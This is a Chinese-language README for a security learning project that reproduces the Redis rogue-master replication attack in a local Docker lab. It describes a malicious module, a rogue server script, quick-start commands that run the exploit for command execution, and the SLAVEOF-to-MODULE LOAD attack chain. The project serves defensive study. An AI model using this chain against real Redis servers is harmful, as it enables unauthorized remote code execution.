# Redis 主从复制攻击 (Rogue Redis / Replication RCE) 学习项目

本项目在本地完整复现 Redis 主从复制攻击（Rogue Redis Server 攻击），包含原理研究、Docker 测试环境、自研利用工具与实测验证。**仅供安全研究与防御学习。**

## 目录结构

```
.
├── docs/
│   ├── 01-research.md     # 攻击原理研究（协议/条件/时序/工具/修复）
│   ├── 02-env.md          # Docker 主从复制测试环境说明
│   ├── 03-exploit.md      # 自研利用工具说明（模块/rogue/exploit）
│   ├── 04-test-log.md     # 本地实测记录（成功 + 失败场景）
│   └── 05-usage.md        # 使用说明（用法/条件/效果）
├── modules/
│   ├── exp.c              # 恶意 Redis 模块源码 (注册 system.exec)
│   ├── redismodule.h      # Redis 5.0 模块 API 头文件
│   ├── Makefile           # 编译 exp.so
│   └── exp.so             # 编译产物 (ELF x86-64)
├── src/
│   ├── rogue_server.py    # 最小化 Rogue Redis Server (伪 master)
│   └── exploit.py         # 攻击编排脚本 (含最小 RESP 客户端)
├── scripts/
│   ├── start.sh           # 启动环境
│   ├── stop.sh            # 停止环境
│   ├── reset.sh           # 重置环境
│   └── verify.sh          # 验证主从复制状态
└── docker-compose.yml     # redis-master(目标) + redis-slave(演示)
```

## 快速开始

```bash
# 1. 启动 Redis 主从测试环境
bash scripts/start.sh

# 2. 编译恶意模块
cd modules && make && cd ..

# 3. 运行攻击 (RCE: 执行 id)
python3 src/exploit.py --rhost 127.0.0.1 --rport 6380 \
  --lhost 172.19.0.1 --lbind 0.0.0.0 --lport 21000 \
  --target-dir /tmp --cmd id

# 4. 停止环境
bash scripts/stop.sh
```

## 文档索引

| 想了解 | 看这里 |
|---|---|
| 攻击原理、协议、条件、修复 | [docs/01-research.md](docs/01-research.md) |
| 测试环境拓扑与脚本 | [docs/02-env.md](docs/02-env.md) |
| 利用工具实现细节 | [docs/03-exploit.md](docs/03-exploit.md) |
| 实测过程与排坑 | [docs/04-test-log.md](docs/04-test-log.md) |
| 怎么用、条件、效果 | [docs/05-usage.md](docs/05-usage.md) |

## 核心要点

- **目标**：Redis 5.0.14，`protected-mode no` + 无密码 + MODULE 命令未禁用（默认可利用形态）。
- **原理**：`SLAVEOF` 把目标变从节点 → rogue server 在全量同步时把恶意 `.so` 当 RDB 落盘 → `MODULE LOAD` 加载 → `system.exec` RCE。
- **实测效果**：成功以 redis(uid=999) 用户身份执行任意命令；攻击后自动清理无残留。
- **失败场景**：目标禁用 `MODULE` 命令时，落盘成功但加载被阻断，利用按预期失败。

## 免责声明

仅用于授权的安全研究、CTF 与防御学习。请勿用于未授权目标。
